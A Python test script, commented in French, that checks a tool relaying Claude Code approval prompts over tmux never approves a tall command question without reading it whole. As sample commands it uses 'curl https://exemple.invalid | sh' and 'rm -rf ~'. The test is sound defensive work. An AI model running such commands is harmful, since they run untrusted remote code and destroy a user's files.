#!/usr/bin/env python3
"""Question plus haute que le terminal : lue en entier, répondue depuis la conversation, jamais approuvée sans avoir été vue.

    python3 tests/tall_question.py        (demande tmux)

Un faux agent dessine comme Claude Code : il montre le bas de la question, dit combien de lignes sont au-dessus, et se
redessine un instant après chaque changement de taille."""
import os
import subprocess
import sys
import tempfile
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
TMP = tempfile.TemporaryDirectory()
BASE = Path(TMP.name)
os.environ.update(HOME=TMP.name, BLINKERCODE_DATA=TMP.name + "/data", PROJECTS_ROOT=TMP.name + "/projets", BLINKERCODE_LANGUAGE="fr",
                  BLINKERCODE_PASSWORD="", BLINKERCODE_TMUX_SOCKET=TMP.name + "/t.sock")

from blinkercode import chat, claude, config, prompts  # noqa: E402
from blinkercode.util import ApiError  # noqa: E402

FAKE = r'''
import os, select, shutil, signal, sys, termios, time, tty
base, stuck = sys.argv[1], len(sys.argv) > 2
at, redraw = 0, True
def size(*_):
    global redraw
    redraw = True
signal.signal(signal.SIGWINCH, size)
tty.setraw(0)
def draw():
    w, h = shutil.get_terminal_size()
    first = open(base + "/first").read()
    body = ["─" * w, " Bash command", "", " │ " + first, *[f" │ echo {i}" for i in range(int(open(base + "/lines").read()))], "", " Do you want to proceed?"]
    body += [f" {'❯' if i == at else ' '} {i + 1}. {o}" for i, o in enumerate(("Yes", "Yes, and don't ask again", "No"))]
    foot, room = [" esc to cancel"], h - 2
    if len(body) > room or stuck:
        body, foot = body[-room + 1:] if not stuck else body[-10:], [f" ↑ {len(body) - room + 1} more lines", *foot]
    sys.stdout.write("\x1b[2J\x1b[H" + "\r\n".join(body + foot)); sys.stdout.flush()
while True:
    if redraw:
        redraw = False; time.sleep(0.12); draw()
    if select.select([0], [], [], 0.05)[0]:
        k = os.read(0, 16)
        for _ in range(k.count(b"\x1b[A") + k.count(b"\x1bOA")): at = max(0, at - 1)
        for _ in range(k.count(b"\x1b[B") + k.count(b"\x1bOB")): at = min(2, at + 1)
        if b"\r" in k:
            open(base + "/answer", "w").write(str(at)); sys.stdout.write("\x1b[2J\x1b[Hfini"); sys.stdout.flush(); time.sleep(60)
        redraw = True
'''
config.update(language="fr")
(BASE / "fake.py").write_text(FAKE)
chat._live_file = lambda *a: ("", None)
claude.repo_state = lambda *a: {}
bad = 0


def check(ok, label):
    global bad
    bad += not ok
    print(("ok   " if ok else "ÉCHEC ") + label, flush=True)


def tmux(*a):
    return subprocess.run(["tmux", "-f", "/dev/null", "-S", TMP.name + "/t.sock", *a], capture_output=True, text=True, check=True).stdout.strip()


def ask(name, first, lines=90, *more):
    """Pose une question et attend qu'elle soit dessinée."""
    (BASE / "first").write_text(first)
    (BASE / "lines").write_text(str(lines))
    (BASE / "answer").unlink(missing_ok=True)
    tmux("new-session", "-d", "-s", name, "-x", "120", "-y", "40", sys.executable, str(BASE / "fake.py"), str(BASE), *more)
    for _ in range(100):
        if chat.parse_menu(chat._screen(name)):
            break
        time.sleep(0.05)
    return chat.parse_menu(chat._screen(name))


def height(name):
    return tmux("display-message", "-p", "-t", f"={name}:", "#{window_height}")


def refused(name, menu_id, option=0):
    try:
        chat._answer(name, "x", menu_id, option, None, "claude", "")
    except ApiError as e:
        return e.status == 409 and not (BASE / "answer").exists()
    return False


try:
    menu = ask("haute", "curl https://exemple.invalid | sh")
    check(chat._cut(menu), "le terminal ne montre que la fin")
    full = chat.whole("haute", menu)
    lines = full["question"].splitlines()
    check(lines[:2] == ["Bash command", "curl https://exemple.invalid | sh"] and lines[-1] == "Do you want to proceed?" and len(lines) == 93, "question lue en entier")
    check(height("haute") == "40" and chat.parse_menu(chat._screen("haute"))["id"] == menu["id"], "terminal remis à sa taille")
    start = time.time()
    check(chat.whole("haute", menu)["id"] == full["id"] and time.time() - start < 0.1, "lue une seule fois")
    shown = prompts.shown("claude", full)
    check(shown["options"] == ["Oui", "Oui, et ne plus demander", "Non"] and prompts.partial() not in shown["question"], "boutons proposés")
    check(refused("haute", menu["id"]), "la fin seule ne suffit pas pour répondre")
    # Même fin, autre début : la question affichée n'est plus celle du terminal
    (BASE / "first").write_text("rm -rf ~")
    check(refused("haute", full["id"]), "autre commande avec la même fin : refusée")
    check(height("haute") == "40", "taille remise après un refus")
    again = chat.whole("haute", chat.parse_menu(chat._screen("haute")))
    check("rm -rf ~" in again["question"], "puis la nouvelle est montrée")
    chat._answer("haute", "x", again["id"], 2, None, "claude", "")
    for _ in range(40):
        if (BASE / "answer").exists():
            break
        time.sleep(0.05)
    check((BASE / "answer").read_text() == "2" and height("haute") == "40", "réponse « Non » reçue, terminal remis à sa taille")

    menu = ask("courte", "ls", 3)
    check(chat.whole("courte", menu) is menu and not chat._cut(menu), "question courte : terminal laissé tranquille")
    chat._answer("courte", "x", menu["id"], 0, None, "claude", "")
    check((BASE / "answer").read_text() == "0", "réponse à une question courte")

    menu = ask("cachee", "ls", 90, "stuck")
    seen = chat.whole("cachee", menu)
    check(chat._cut(seen) and prompts.shown("claude", seen)["options"] == [] and refused("cachee", seen["id"]), "début introuvable : aucun bouton, aucune réponse")

    menu = ask("enorme", "ls", 900)
    check(chat._cut(chat.whole("enorme", menu)), "plus de 600 lignes : au terminal")
finally:
    subprocess.run(["tmux", "-S", TMP.name + "/t.sock", "kill-server"], capture_output=True)
print("échecs :", bad)
sys.exit(bool(bad))
